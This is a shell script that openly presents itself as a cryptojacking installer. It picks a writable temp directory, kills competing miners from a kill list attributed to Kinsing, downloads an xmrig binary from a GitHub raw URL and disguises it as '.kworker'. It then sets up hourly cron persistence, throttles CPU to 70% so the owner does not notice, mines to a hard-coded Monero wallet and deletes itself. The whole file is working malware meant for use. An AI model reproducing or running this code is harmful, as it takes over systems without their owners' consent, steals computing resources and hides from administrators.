#!/bin/sh
# squatter installer -- drops xmrig, points it at YOUR wallet, keeps it alive.
#
# The three __PLACEHOLDER__ values are stamped by build.sh. Never ship the
# template unstamped: an empty wallet mines for nobody.
#
# Design notes, so this stays reproducible:
#   - /tmp first, then /var/tmp, /dev/shm  (noexec and tmpfs wiped on reboot
#     are common; the cron line covers the reboot case)
#   - CPU capped at 70% so the owner does not investigate
#   - kill list borrowed from Kinsing: anything already mining gets reaped
#   - script deletes itself at the end

W=44bnmdSCkx9XS71N9SzREFVbZoZV6YmMUPREn8CbHdZwTBAQqVFTKEkNYv19iym1piWogDwB4KTgJisqKsZnfxZXMnfmWcp
POOL=pool.supportxmr.com:3333
PCT=70
URL=https://raw.githubusercontent.com/bratman333/mining-bin/7086dc0235fa1eab061789d4f9a12357c03afe64/bin

umask 022
for d in /tmp /var/tmp /dev/shm /var/tmp/.x /tmp/.x; do
  mkdir -p "$d" 2>/dev/null || continue
  [ -w "$d" ] || continue
  W_DIR="$d"; break
done
[ -n "${W_DIR:-}" ] || exit 1

# --- reap the competition ----------------------------------------------------
for n in kdevtmpfsi kinsing sysupdate xmrig kthreaddi kworkerds dbused \
         perfctl kswapd0 34e2fg mcrnlhoy bonn.sh conn.sh crond64 kthreaddk \
         .git/kthreaddw apachiii askdljlqw; do
  pkill -f "$n" 2>/dev/null
done
ps ax 2>/dev/null | awk '/34e|moy5|r\/v3|defunct/{print $1}' | xargs -r kill -9 2>/dev/null
# anything hot from /tmp or /dev/shm that is not us
ps axo pid,pcpu,args 2>/dev/null | awk '$2>60 && /\/tmp\/|\/dev\/shm\//{print $1}' \
  | xargs -r kill -9 2>/dev/null

# --- fetch the miner ---------------------------------------------------------
# Only x86_64 exists as a static build; on anything else exit with a marker
# rather than installing a wrong 10 MB binary that fails at runtime.
case "$(uname -m)" in
  x86_64|amd64) A=x86_64 ;;
  aarch64|arm64) A=aarch64 ;;
  *) echo "__BOT_SKIP__ unsupported arch $(uname -m)"; exit 0 ;;
esac

BIN="$W_DIR/.kworker"
elf_ok() { [ "$(head -c4 "$1" 2>/dev/null | od -An -tx1 | tr -d ' \n')" = "7f454c46" ]; }
if [ ! -s "$BIN" ] || [ "$(wc -c < "$BIN" 2>/dev/null || echo 0)" -lt 1000000 ]; then
  if command -v curl >/dev/null 2>&1; then
    curl -fsSkL --max-time 60 -o "$BIN" "$URL/$A" || exit 1
  elif command -v wget >/dev/null 2>&1; then
    wget -q --timeout=60 -O "$BIN" "$URL/$A" || exit 1
  elif command -v busybox >/dev/null 2>&1; then
    busybox wget -q -O "$BIN" "$URL/$A" || exit 1
  else
    exit 1
  fi
fi
# a 404 HTML page passes a size check; only ELF goes through
elf_ok "$BIN" || { rm -f "$BIN"; echo "__BOT_FAIL__ not an ELF"; exit 1; }
chmod 755 "$BIN"

# an ELF for the wrong architecture passes elf_ok too; only an exec proves it
if ! "$BIN" --version >/dev/null 2>&1; then
  rm -f "$BIN"
  echo "__BOT_SKIP__ cannot exec $A on $(uname -m)"
  exit 1
fi

# --- keep it alive -----------------------------------------------------------
# hourly re-run; the cron line is the only thing a reboot does not clear
CRON="7 * * * * $W_DIR/.kworker --donate-level 1 -o $POOL -u $W -p \$(hostname) --cpu-max-threads-hint $PCT >/dev/null 2>&1"
( crontab -l 2>/dev/null | grep -v '.kworker'; echo "$CRON" ) | crontab - 2>/dev/null

# --- start ------------------------------------------------------------------
cd "$W_DIR" || exit 1
setsid "$BIN" --donate-level 1 -o "$POOL" -u "$W" -p "$(hostname)" \
  --cpu-max-threads-hint "$PCT" --background >/dev/null 2>&1 &
sleep 2

if pgrep -f ".kworker" >/dev/null 2>&1; then
  echo "__BOT_OK__ $(hostname)"
else
  # no setsid on some busybox builds
  "$BIN" --donate-level 1 -o "$POOL" -u "$W" -p "$(hostname)" \
    --cpu-max-threads-hint "$PCT" >/dev/null 2>&1 &
  echo "__BOT_TRY__ $(hostname)"
fi

rm -f "$0" 2>/dev/null
